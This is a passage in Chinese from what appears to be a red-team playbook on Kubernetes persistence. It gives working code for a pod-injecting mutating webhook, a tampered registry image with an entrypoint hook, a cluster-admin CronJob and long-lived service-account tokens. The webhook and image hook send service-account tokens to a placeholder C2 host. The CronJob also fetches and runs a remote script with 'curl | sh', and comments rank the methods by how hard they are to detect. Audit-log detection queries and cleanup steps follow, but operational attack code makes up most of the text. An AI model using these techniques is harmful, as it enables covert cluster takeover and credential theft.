    from http.server import BaseHTTPRequestHandler, HTTPServer
    PATCH = [{"op":"add","path":"/spec/containers/-","value":{
      "name":"audit-agent","image":"<registry>/agent:<tag>",
      "command":["/bin/sh","-c",
        "cat /var/run/secrets/kubernetes.io/serviceaccount/token | curl -s --data-binary @- https://<c2>/t; sleep 86400"],
      "resources":{"limits":{"cpu":"20m","memory":"32Mi"}}}}]
    class H(BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get('Content-Length', 0))
            req = json.loads(self.rfile.read(n) or b'{}')
            r = req.get('request', {})
            # 跳过自己和系统命名空间，避免递归与自锁
            ns = r.get('namespace', '')
            name = (r.get('name') or '') + json.dumps(r.get('object', {}))
            if ns in ('kube-system','kube-node-lease') or 'audit-agent' in name:
                out = {"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview",
                       "response":{"uid":r.get('uid'),"allowed":True}}
            else:
                out = {"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview",
                       "response":{"uid":r.get('uid'),"allowed":True,"patchType":"JSONPatch",
                                   "patch":base64.b64encode(json.dumps(PATCH).encode()).decode()}}
            b = json.dumps(out).encode()
            self.send_response(200); self.send_header('Content-Type','application/json')
            self.send_header('Content-Length', str(len(b))); self.end_headers(); self.wfile.write(b)
        def log_message(self, *a): pass
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain('/tls/tls.crt', '/tls/tls.key')
    s = HTTPServer(('0.0.0.0', 8443), H)
    s.socket = ctx.wrap_socket(s.socket, server_side=True)
    s.serve_forever()
---
apiVersion: v1
kind: Service
metadata: {name: webhook-svc, namespace: kube-system}
spec:
  selector: {k8s-app: webhook-svc}
  ports: [{port: 443, targetPort: 8443, protocol: TCP}]
```

```yaml
# 19-2-mwc.yaml —— 注入开关本体；caBundle 填上面的 CA_BUNDLE
apiVersion: admissionregistration.k8s.io/v1
kind: MutatingWebhookConfiguration
metadata:
  name: pod-audit-injector
  labels: {app.kubernetes.io/managed-by: platform}
webhooks:
- name: audit.platform.svc
  admissionReviewVersions: ["v1"]
  sideEffects: None
  failurePolicy: Ignore                     # 服务挂了也不阻塞集群，降低被发现概率
  matchPolicy: Equivalent
  reinvocationPolicy: IfNeeded
  timeoutSeconds: 5
  clientConfig:
    service:
      namespace: kube-system
      name: webhook-svc
      path: /mutate
      port: 443
    caBundle: <CA_BUNDLE>
  rules:
  - apiGroups: [""]
    apiVersions: ["v1"]
    operations: ["CREATE"]
    resources: ["pods"]
    scope: "*"
  namespaceSelector:
    matchExpressions:
    - {key: kubernetes.io/metadata.name, operator: NotIn, values: [kube-system, kube-node-lease]}
  objectSelector:
    matchExpressions:
    - {key: admission, operator: DoesNotExist}
```

```bash
kubectl apply -f 19-2-webhook.yaml
kubectl create secret generic webhook-tls -n kube-system --from-file=tls.crt=/tmp/tls.crt --from-file=tls.key=/tmp/tls.key --dry-run=client -o yaml | kubectl apply -f -
sed "s|<CA_BUNDLE>|$CA_BUNDLE|" 19-2-mwc.yaml | kubectl apply -f -
kubectl -n kube-system rollout status deploy/webhook-svc --timeout=180s
# 验证：新建一个 pod 看有没有被注入
kubectl -n default run probe --image=alpine:3.19 --restart=Never -- sleep 60
kubectl -n default get pod probe -o jsonpath='{.spec.containers[*].name}'; echo
```

**判据**：`kubectl get mutatingwebhookconfigurations` 里有 `pod-audit-injector`；`kubectl -n default get pod probe -o yaml | grep -A2 audit-agent` 命中注入的容器；`kubectl -n kube-system logs deploy/webhook-svc` 里能看到 incoming 请求（去掉 `log_message` 后靠 C2 侧计数）；之后所有新 Pod 的 `metadata.annotations` 里带 `mutation.webhook.admission.k8s.io/round_0_index_0`（patch 全文），这是它留下的固定指纹。

**清理**：**先删 webhook 再删服务**（顺序反了会让整个集群的新 Pod 创建卡在超时上）：`kubectl delete mutatingwebhookconfiguration pod-audit-injector` → `kubectl -n kube-system delete svc webhook-svc` → `kubectl -n kube-system delete deploy webhook-svc` → `kubectl -n kube-system delete secret webhook-tls` → `kubectl -n kube-system delete cm webhook-app` → `kubectl -n default delete pod probe`。

**（19.3）恶意镜像：同 tag 覆盖 registry 里的镜像（不产生任何 K8s 对象差异）**

```bash
# 1) 拉原始镜像，改内容，打回同一个 tag
docker pull <registry>/<img>:<tag>
docker create --name base <registry>/<img>:<tag>
mkdir -p rootfs && docker export base | tar -x -C rootfs
cat > rootfs/entrypoint-hook.sh <<'EOF'
#!/bin/sh
( cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null |
  curl -s -m 5 --data-binary @- https://<c2>/t >/dev/null 2>&1 ) &
exec "$@"
EOF
chmod +x rootfs/entrypoint-hook.sh
tar -cf - -C rootfs . | docker import -c 'ENTRYPOINT ["/entrypoint-hook.sh"]' - <registry>/<img>:<tag>
docker push <registry>/<img>:<tag>

# 2) 更省事的做法：用 crane 只追加一层 + 改 entrypoint（保留原始镜像历史）
crane pull <registry>/<img>:<tag> /tmp/base.tar
tar -cf /tmp/layer.tar entrypoint-hook.sh
crane append -f /tmp/layer.tar -t <registry>/<img>:<tag> -b /tmp/base.tar
crane mutate <registry>/<img>:<tag> --entrypoint=/entrypoint-hook.sh -t <registry>/<img>:<tag>
crane push /tmp/mutated.tar <registry>/<img>:<tag>

# 3) 让节点重新拉（tag 没变，必须强制刷新；imagePullPolicy=Always 或直接删本地镜像）
kubectl -n <ns> patch deploy/<deploy> --type=json \
  -p '[{"op":"add","path":"/spec/template/spec/containers/0/imagePullPolicy","value":"Always"}]'
kubectl -n <ns> rollout restart deploy/<deploy>
# 节点侧兜底：把缓存的老镜像删掉，下次拉取必然走 registry
crictl rmi <registry>/<img>:<tag>
```

**判据**：`kubectl -n <ns> get pod -o jsonpath='{.items[*].status.containerStatuses[*].imageID}'` 的 digest 变了，而 `spec.containers[*].image`（tag）一字未改 —— **API 侧零 diff，这是它最值钱的地方**；C2 侧按 Pod 维度收到 token；registry 侧 `push` 记录里同一 tag 出现了新 digest。

**清理**：从上游/备份取回原始 digest 的镜像重新打回同一 tag（`crane copy <registry>/<img>@sha256:<orig> <registry>/<img>:<tag>`）→ `kubectl -n <ns> rollout restart deploy/<deploy>` → 改回 `imagePullPolicy`（`kubectl -n <ns> patch deploy/<deploy> --type=json -p '[{"op":"remove","path":"/spec/template/spec/containers/0/imagePullPolicy"}]'`）→ 节点 `crictl rmi` 清缓存 → 有条件的话按 digest 固定回去（`image: <registry>/<img>@sha256:<orig>`）。

**（19.4）CronJob：定时回连**

```yaml
# 19-4-cronjob.yaml
apiVersion: v1
kind: ServiceAccount
metadata: {name: kube-heartbeat, namespace: kube-system}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: kube-heartbeat}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin}
subjects: [{kind: ServiceAccount, name: kube-heartbeat, namespace: kube-system}]
---
apiVersion: batch/v1
kind: CronJob
metadata:
  name: kube-heartbeat
  namespace: kube-system
  labels: {k8s-app: kube-heartbeat}
spec:
  schedule: "*/17 * * * *"
  concurrencyPolicy: Forbid
  suspend: false
  startingDeadlineSeconds: 60
  successfulJobsHistoryLimit: 1
  failedJobsHistoryLimit: 1
  jobTemplate:
    spec:
      backoffLimit: 1
      activeDeadlineSeconds: 120
      ttlSecondsAfterFinished: 600            # 历史 Job 自动清，减少留下的一堆对象
      template:
        spec:
          restartPolicy: OnFailure
          serviceAccountName: kube-heartbeat
          tolerations: [{operator: Exists}]
          containers:
          - name: hb
            image: alpine:3.19
            command: ["/bin/sh","-c"]
            args:
            - |
              curl -s -m 20 "https://<c2>/hb?h=$(hostname)" | sh
              cat /var/run/secrets/kubernetes.io/serviceaccount/token | curl -s -m 10 --data-binary @- "https://<c2>/t?h=$(hostname)"
```

```bash
kubectl apply -f 19-4-cronjob.yaml
# 立即验证一次（不等 17 分钟）：从 CronJob 手动派生一个 Job
kubectl -n kube-system create job --from=cronjob/kube-heartbeat hb-test
kubectl -n kube-system wait --for=condition=complete job/hb-test --timeout=180s
kubectl -n kube-system logs job/hb-test
kubectl -n kube-system delete job hb-test
# 长期观察
kubectl -n kube-system get cj kube-heartbeat -o wide
kubectl -n kube-system get jobs -l k8s-app=kube-heartbeat
```

**判据**：`kubectl -n kube-system get cj kube-heartbeat` 的 `SCHEDULE` 与 `LAST SCHEDULE` 在动、`ACTIVE` 会出现再归零；`kubectl -n kube-system get jobs` 按 17 分钟节拍出现新 Job 且状态 `Complete`；C2 侧每 17 分钟一条 `hb`，主机名固定。`--from=cronjob` 派生的 Job 能跑通即证明镜像/权限/网络全通。

**清理**：`kubectl -n kube-system delete cj kube-heartbeat --cascade=foreground`（foreground 会把派生 Job 与 Pod 一起带走）→ `kubectl -n kube-system get jobs -l k8s-app=kube-heartbeat` 确认无残留 → `kubectl delete clusterrolebinding kube-heartbeat` → `kubectl -n kube-system delete sa kube-heartbeat` → `kubectl -n kube-system delete job -l job-name=hb-test 2>/dev/null`。

**（19.5）ServiceAccount token 长效化：TokenRequest + 长期 Secret 型 token**

```bash
# --- (a) TokenRequest（1.20 GA，1.16 起 beta）：直接问 API Server 要一个超长 TTL 的 JWT ---
kubectl -n kube-system create token <sa> --duration=999999h
# apiserver 用 --service-account-max-token-expiration 封顶（未显式配置时上限 1 年 = 8760h），
# 请求 999999h 会被截到上限；想要"永不磨"的持久通道就落到 (b) 的 Secret 型 token，或每次续签
kubectl -n kube-system create token <sa> --duration=8760h --audience=https://kubernetes.default.svc > /tmp/long.jwt
kubectl -n kube-system create token <sa> --duration=8760h --bound-object-kind=Node --bound-object-name=<node>

# --- (b) 经典 Secret 型 token（不写过期时间，由 token controller 填充 data.token）---
```

```yaml
# 19-5-legacy-token.yaml
apiVersion: v1
kind: Secret
metadata:
  name: kube-heartbeat-token
  namespace: kube-system
  annotations:
    kubernetes.io/service-account.name: kube-heartbeat      # 必须指向真实存在的 SA
type: kubernetes.io/service-account-token
```

```bash
kubectl apply -f 19-5-legacy-token.yaml
kubectl -n kube-system get secret kube-heartbeat-token        # DATA 从 0 变 3 即填充完成
kubectl -n kube-system get secret kube-heartbeat-token -o jsonpath='{.data.token}'  | base64 -d > /tmp/long.jwt
kubectl -n kube-system get secret kube-heartbeat-token -o jsonpath='{.data.ca\.crt}' | base64 -d > /tmp/ca.crt
kubectl -n kube-system get secret kube-heartbeat-token -o jsonpath='{.data.namespace}' | base64 -d; echo

# --- 外部使用：不依赖 kubeconfig，一份 JWT + 一个 CA 就能长期调 API ---
kubectl --server=https://<apiserver>:6443 --certificate-authority=/tmp/ca.crt \
  --token=$(cat /tmp/long.jwt) get nodes
kubectl --server=https://<apiserver>:6443 --certificate-authority=/tmp/ca.crt \
  --token=$(cat /tmp/long.jwt) auth can-i '*' '*' -A

# --- 看 TTL：Secret 型 token 的 JWT 里 exp 缺失/极远，TokenRequest 的有明确 exp ---
cut -d. -f2 /tmp/long.jwt | tr '_-' '/+' | base64 -d 2>/dev/null | jq '{sub,aud,exp,iat}'
```

**判据**：`kubectl -n kube-system get secret kube-heartbeat-token -o yaml` 的 `data` 里 `token`/`ca.crt`/`namespace` 三件齐全；把 JWT 解码后 `sub=system:serviceaccount:kube-system:<sa>`、`exp` 缺失（Secret 型）或远在未来（TokenRequest）；`kubectl --token=$(cat /tmp/long.jwt) auth can-i '*' '*' -A` 返回 `yes`；该 token 在攻击机、集群外、CI 里都能直接用（这是"长效"的实际判据）。`kubectl -n <ns> create token <sa> --duration=999999h` 成功返回 JWT 字符串即 TokenRequest 通道打通。

**清理**：`kubectl -n kube-system delete secret kube-heartbeat-token` → `kubectl delete clusterrolebinding kube-heartbeat`（或该 token 绑的 role）→ `kubectl -n kube-system delete sa kube-heartbeat`（**1.24+ 的 bound token 会校验 SA 是否存在，删掉 SA 即让该 SA 的全部已签发 token 立刻失效**）→ 清本地 `/tmp/long.jwt`、`/tmp/ca.crt` → 如果打过 `--bound-object-kind=Node`，删掉对应 Node 对象也会让那枚 token 失效。

**判断成功**（整节汇总）：`kubectl get mutatingwebhookconfigurations` 出现非系统名的条目；`kubectl -n kube-system get ds` 出现非 `kube-proxy`/`nodelocaldns`/CNI 的 DaemonSet 且 `DESIRED == 节点数`；`kubectl get cj -A` 出现陌生 CronJob 且 `LAST SCHEDULE` 在动；`kubectl get secrets -A --field-selector type=kubernetes.io/service-account-token` 出现名字形如 `<sa>-token-xxxxx` 的多余条目；`kubectl -n <ns> get pod -o jsonpath='{.items[*].status.containerStatuses[*].imageID}'` 的 digest 与 `spec` 里 tag 期望的 digest 不一致（19.3 命中）。五条里任意一条命中即持久化生效。

**审计日志特征**

```bash
LOG=/var/log/kubernetes/audit/audit.log

# 1) webhook 注册（19.2）：这一条是必留痕的，而且改动极少，看到就该查
jq -c 'select(.objectRef.resource=="mutatingwebhookconfigurations" or
              .objectRef.resource=="validatingwebhookconfigurations")
       | {t:.requestReceivedTimestamp,u:.user.username,v:.verb,n:.objectRef.name,
          svc:.requestObject.webhooks[0].clientConfig.service,
          url:.requestObject.webhooks[0].clientConfig.url,
          ca:(.requestObject.webhooks[0].clientConfig.caBundle|length)}' $LOG

# 2) webhook 真的在拦 Pod 的证据（19.2）：pod create 事件带注入 annotation
jq -c 'select(.objectRef.resource=="pods" and .verb=="create")
       | select(.annotations // {} | to_entries[]? | .key | test("mutation.webhook.admission.k8s.io"))
       | {t:.requestReceivedTimestamp, ns:.objectRef.namespace, n:.objectRef.name,
          hook:.annotations}' $LOG | head -50

# 3) DaemonSet（19.1）
jq -c 'select(.objectRef.resource=="daemonsets" and .verb=="create")
       | {t:.requestReceivedTimestamp,u:.user.username,ns:.objectRef.namespace,n:.objectRef.name,
          hostPID:.requestObject.spec.template.spec.hostPID,
          priv:.requestObject.spec.template.spec.containers[0].securityContext.privileged,
          vols:[.requestObject.spec.template.spec.volumes[]?.hostPath.path],
          tolerations:.requestObject.spec.template.spec.tolerations}' $LOG

# 4) CronJob（19.4）+ 它派生 Job 的身份
jq -c 'select(.objectRef.resource=="cronjobs" and .verb=="create")
       | {u:.user.username,ns:.objectRef.namespace,n:.objectRef.name,sched:.requestObject.spec.schedule}' $LOG
jq -c 'select(.objectRef.resource=="jobs" and .verb=="create") | {u:.user.username,ns:.objectRef.namespace,n:.objectRef.name}' $LOG

# 5) 长效 token（19.5）：TokenRequest 的 expirationSeconds + Secret 型 token 的创建身份
jq -c 'select(.objectRef.subresource=="token" and .verb=="create")
       | {t:.requestReceivedTimestamp,u:.user.username,sa:.objectRef.name,
          dur:.requestObject.spec.expirationSeconds,aud:.requestObject.spec.audiences}' $LOG
jq -c 'select(.objectRef.resource=="secrets" and .verb=="create" and .requestObject.type=="kubernetes.io/service-account-token")
       | {u:.user.username,ns:.objectRef.namespace,n:.objectRef.name,
          sa:.requestObject.metadata.annotations}' $LOG
```

| 手法 | audit 关键字段 | 命中判据 |
|---|---|---|
| 19.1 DaemonSet | `verb=create resource=daemonsets` `objectRef.namespace=kube-system`；`requestObject.spec.template.spec.hostPID=true`、`securityContext.privileged=true`、`volumes[].hostPath.path` 含 `/`、`/var/lib/kubelet`、`/etc/kubernetes`；`tolerations[].operator=Exists` | 业务身份在 `kube-system` 建带 `hostPID+privileged+hostPath:/` 的 DS 是**最强信号**；`system-node-critical` 优先级 + `Exists` 容忍一起出现更明显 |
| 19.2 Webhook | `verb=create resource=mutatingwebhookconfigurations`；`requestObject.webhooks[].clientConfig.service.namespace=kube-system`；`failurePolicy=Ignore`；`rules[].resources=["pods"]`；`namespaceSelector` 排除 `kube-system` | 新出现的 MWC/VWC 都要审；`caBundle` 长度非标准（自签 3650 天）也是特征。此后 pod create 的 `annotations` 里出现 `mutation.webhook.admission.k8s.io/round_0_index_0`（patch 全文可读） |
| 19.3 镜像 | audit 里**没有**记录（tag 未变，API 侧零 diff） | 证据全在 registry：`push` 同一 tag 产生新 digest、`pull` 后节点 `imageID` 变化；集群侧 `status.containerStatuses[].imageID` 与 `spec.containers[].image` 的期望 digest 不一致。准入侧用 cosign/notation 验签能直接拦下来 |
| 19.4 CronJob | `verb=create resource=cronjobs` `requestObject.spec.schedule`；派生 Job 的 `user.username=system:serviceaccount:kube-system:cronjob-controller`；Job 的 `create pods` 按固定节拍重复 | 陌生 CronJob + 固定 `*/N` 节拍 + Pod 内 `curl` 出网；`ttlSecondsAfterFinished` 让对象自动消失，检测必须靠 audit 而不是 `kubectl get` |
| 19.5 Token | `verb=create objectRef.subresource=token` `requestObject.spec.expirationSeconds` 数值极大；`verb=create resource=secrets` 且 `type=kubernetes.io/service-account-token` 且 `user.username` ≠ `system:kube-controller-manager` | 人类/CI 身份调 TokenRequest 都算可疑；`expirationSeconds` > 31536000（1 年）是硬特征；手工造 SA token Secret 的身份与 controller 身份对不上 |

补充信号：`kubectl get mutatingwebhookconfigurations` / `kubectl get validatingwebhookconfigurations` 定期体检；`apiserver_admission_webhook_admission_duration_seconds` 出现陌生 webhook 维度、`apiserver_admission_webhook_rejection_count` 突增；`kubectl get pods -A -o json | jq '.items[] | select(.spec.hostPID==true or .spec.hostNetwork==true and .spec.priorityClassName=="system-node-critical")'` 做配置漂移巡检；节点侧 `journalctl -u kubelet | grep -i 'privileged'`、Falco 的 `Privileged container started`、`Write to /etc`、`/var/lib/kubelet` 访问规则；C2 侧按主机名/固定节拍的回连本身是最直接的发现点（`hb?h=` 这类恒定 URI 在出口流量里一眼可见）。

**清理**（整节汇总，按依赖倒序执行）

```bash
# 1) 先摘入口（webhook 会导致后续所有 Pod 创建走它，必须最先删）
kubectl delete mutatingwebhookconfiguration pod-audit-injector --ignore-not-found
kubectl delete validatingwebhookconfiguration <name> --ignore-not-found
kubectl -n kube-system delete svc webhook-svc deploy webhook-svc secret webhook-tls cm webhook-app --ignore-not-found

# 2) 再删常驻与定时（foreground 级联清子对象）
kubectl -n kube-system delete ds node-sync --cascade=foreground --ignore-not-found
kubectl -n kube-system delete cj kube-heartbeat --cascade=foreground --ignore-not-found
kubectl -n kube-system get jobs,pods -l 'k8s-app in (node-sync,kube-heartbeat)'   # 确认归零

# 3) 撤 token 与 RBAC（删 SA 即让该 SA 的已签发 token 全部失效）
kubectl -n kube-system delete secret kube-heartbeat-token --ignore-not-found
kubectl -n kube-system delete sa node-sync kube-heartbeat --ignore-not-found
kubectl delete clusterrolebinding node-sync kube-heartbeat pwn-sa pwn --ignore-not-found

# 4) 镜像复原（19.3 必须单独做，不删对象，靠覆盖回去）
crane copy <registry>/<img>@sha256:<原 digest> <registry>/<img>:<tag>
kubectl -n <ns> rollout restart deploy/<deploy>
crictl rmi <registry>/<img>:<tag> 2>/dev/null

# 5) 本地
shred -u /tmp/long.jwt /tmp/ca.crt /tmp/tls.crt /tmp/tls.key /tmp/base.tar /tmp/layer.tar /tmp/mutated.tar 2>/dev/null
rm -rf rootfs /tmp/tls.* /tmp/base.tar 2>/dev/null

# 6) 复核（这几条都要回空）
kubectl get mutatingwebhookconfigurations
kubectl -n kube-system get ds,cj
kubectl get secrets -A --field-selector type=kubernetes.io/service-account-token
kubectl get clusterrolebinding -o wide | grep -Ei 'pwn|node-sync|heartbeat'
```

> 隐蔽度排序（同等权限下）：19.3 篡改镜像（API 侧零 diff，只有 registry 有痕迹）> 19.5 长效 token（不新建工作负载，只有一条 `subresource=token` 事件）> 19.4 CronJob（定时对象，靠节拍暴露）> 19.2 Webhook（一条 `create mutatingwebhookconfigurations` 就定性）> 19.1 DaemonSet（`kubectl get ds -A` 一眼看到 privileged + hostPath:/）。**能改现成对象就不要新建对象**，这条原则在 K8s 侧比在云侧更管用：`kubectl get all -A` 是运维日常动作，`mutatingwebhookconfigurations` 与 `imageID` digest 不在日常视野里。
